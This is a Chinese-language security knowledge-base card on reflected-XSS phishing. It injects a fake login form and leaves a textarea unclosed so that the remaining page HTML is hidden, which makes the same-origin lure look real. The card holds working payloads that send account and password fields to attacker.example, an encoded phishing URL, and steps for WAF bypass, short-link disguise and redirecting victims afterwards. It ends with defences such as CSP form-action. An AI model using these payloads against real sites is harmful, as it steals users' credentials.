---
id: web-generic-xss-reflected-form-phishing-textarea-absorb
title: 反射型 XSS 注入伪造登录表单：未闭合 textarea 吸收尾部 HTML 的同源钓鱼
type: scenario
domain: web
path: web/generic/xss
technique: reflected-xss-form-phishing-textarea-absorb
tags:
- xss
- reflected
- phishing
- form-injection
- textarea
- credential-harvest
- waf-bypass
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V912
  verified_at: '2026-11-17T16:32:27+08:00'
  notes: 20 张图全部读取并与原文核对一致（Xray 反射 XSS、461 云 WAF 拦截、Burp Intruder 中 form/button/formaction/textarea 组合绕过、python http.server 本地测试、ximalaya referer 校验失败 500、runoob 外网测试成功、逐步改进的伪造表单、小码短链接生成）。payload、formaction/form action 两种写法、未闭合 textarea 吸收尾部 HTML 的机制与限制条件均与原文相符；非组件类无 affected_versions 正确；未实测复现。dedup 无同链候选（KB 无 XSS 钓鱼表单主题卡），dup-scan 无涉及本篇 pair。
url: /docs/web/generic/xss/web-generic-xss-reflected-form-phishing-textarea-absorb/
draft: false
kb_aliases:
- XSS 钓鱼
- 伪造登录框
- 未闭合 textarea 吸收页面代码
- formaction 钓鱼
- 反射型 XSS 凭据窃取
---

## 一句话结论

当反射型 XSS 注入点位于 HTML 属性/文本上下文时，用 `">` 闭合上下文后注入 `<form action=攻击者地址>` 伪造登录框，并在末尾放一个**不闭合的 `<textarea>`**——HTML 解析器会把其后的整段页面 HTML（重复反射、脚本、样式等冗余代码）当作文本吸收，页面结构不再破碎；受害者看到的仍是受信任站点的真实域名页面，输入的账号密码经表单直接提交到攻击者服务器，实现高可信度的同源钓鱼凭据窃取。

## 原理

- **标签级注入**：`">` 先闭合当前属性引号和标签，使后面注入的 `<form>`、`<input>`、`<button>` 在解析树中成为正常的表单元素；相比 `alert()` 弹窗型 payload，表单注入利用的是页面渲染能力，受害者无需理解任何技术细节。
- **formaction 提交到外域**：HTML5 的 `<button formaction="//attacker/">` 可覆盖所属表单/默认的提交地址，把提交导向任意域名；也可以直接用 `<form action="http://attacker/">`。表单内 `<input name=account>`/`name=pwd>` 的键值会以 GET/POST 参数外带到攻击者服务器。
- **未闭合 textarea 的吸收作用**：`<textarea>` 的内容模型是 RCDATA，解析器读到 `<textarea>` 开始标签后，会把之后的一切（直到遇到 `</textarea>`）当作文本内容显示。反射型 XSS 通常出现在长页面中间，注入的 form 之后紧跟着页面原有的大量 HTML（脚本、样式、视频播放器代码、参数在多处反射产生的重复片段）。把 `<textarea>` 留在未闭合状态，这些"垃圾"全部被收进文本域，不再渲染成可见源码或破坏伪造表单布局，页面看起来干净可信。该文本域还可带 `name=x`，顺带作为字段把吸收的内容传给攻击者（可选）。
- **同源可信度**：伪造表单渲染在受害者站点的真实 URL 下（如 `https://victim/video.asp?videoid=...`），不是 iframe 或仿冒域名，地址栏、证书、品牌页面元素全部真实；结合短链接服务把超长参数 URL 伪装成短链接，进一步降低受害者警惕。
- **闭环**：攻击者服务器落盘凭据后 302 跳转到站点真实登录页，受害者会以为刚才只是一次普通登录或页面刷新，难以察觉。

## 触发条件

- 存在可注入 HTML 标签的反射型（或存储型）XSS 点，且反射内容不被 HTML 实体化。
- WAF 允许表单类标签：文中 `<img src=1 onerror=alert(...)>` 被云 WAF 拦截（461），而 `<form><button formaction=...><textarea>` 组合未被拦截；可用 Burp Intruder 对标签/属性组合做 fuzz。
- 注入点之后有足够的页面 HTML 供 textarea 吸收；参数在页面中被多处反射时，会同时出现多个伪造表单，需要靠 textarea 吸收后续重复片段或选择合适反射位置。
- 钓鱼本质需要诱导受害者访问并输入凭据（可配合短链接）。

## 利用步骤

1. 定位反射参数与上下文，用 `">` 试探闭合；先以 `<form><button formaction=//attacker>XSS</button><textarea name=x>` 验证按钮可点击跳转。
2. 搭建接收服务（本地验证可用 `python -m http.server 8000`，观察带外参数；实战用自建后端记录 account/pwd）。
3. 构造最终钓鱼 payload：`<form action="http://attacker/">` 内放置 account/password 输入框与 Login 按钮，末尾接不闭合的 `<textarea rows="1" cols="30">` 并写入诱导文案（如 please enter your account and password to login.）。
4. 对 payload 做 URL 编码拼接到漏洞 URL，用短链接服务缩短后发送给受害者。
5. 受害者输入凭据提交 → 攻击者服务器接收账号密码 → 跳转真实登录页完成伪装。

## PoC

```html
"><form><button formaction=http://127.0.0.1:8000/>clickMe</button><textarea name=x>
```

```html
"><form action="http://attacker.example/">
account: <input type="text" name="account"><br>
password: <input type="text" name="pwd"><br>
<input type="submit" value="Login">
</form><textarea rows="1" cols="30">
please enter your account and password to login.
```

```text
# 拼接后的钓鱼链接（URL 编码后）：
# https://victim/video.asp?videoid=%22%3E%3Cform%20action%3D%22http://attacker.example/%22%3E
#   account%3A%20%3Cinput%20type%3D%22text%22%20name%3D%22account%22%3E...
# 提交后攻击者侧收到的请求：
# GET /?account=<输入账号>&pwd=<输入密码>
```

## 变体与关联

- 与 [[web-generic-xss-profile-biography-textarea-breakout-stored]]、[[web-generic-xss-xhcms-adset-ad1-textarea-breakout]] 方向相反：那些卡是从 textarea 文本上下文逃逸出来执行脚本，本卡是用未闭合 textarea 作为"吸收槽"改善注入后的页面渲染。
- 与点击劫持/iframe 钓鱼相比：本卡不依赖 iframe 与透明覆盖，直接在受害站点原页面渲染伪造表单，地址栏完全真实，可信度更高，但需要 XSS 注入点。
- 存储型 XSS（评论、个人资料、留言）中同样可植入该表单实现持久化钓鱼，影响所有访问者。
- 若页面 CSP 允许外域表单提交，则该手法不受 CSP 脚本限制影响（form-action 未被限制时纯 HTML 即可完成）。

## 检测与防御

- 对反射点做上下文相关的 HTML 编码/转义，杜绝标签级注入；对富文本使用白名单 sanitizer 并禁止 `form`、`textarea`、`button`、`formaction` 等标签/属性。
- 部署 CSP：`form-action 'self'` 可阻断表单提交到外域，配合 `frame-ancestors`、`base-uri` 等指令降低钓鱼可行性。
- WAF/网关检测 URL 与参数中的 `<form`、`formaction`、`<textarea` 组合及明显的凭据字段名；短链接域名可做信誉拦截。
- 监控页面中出现的非本站表单 action；发现 XSS 时优先评估是否被用于钓鱼而非弹窗。
- 用户侧：不在页面内嵌表单中输入凭据需结合地址栏与站点确认；钓鱼识别培训。
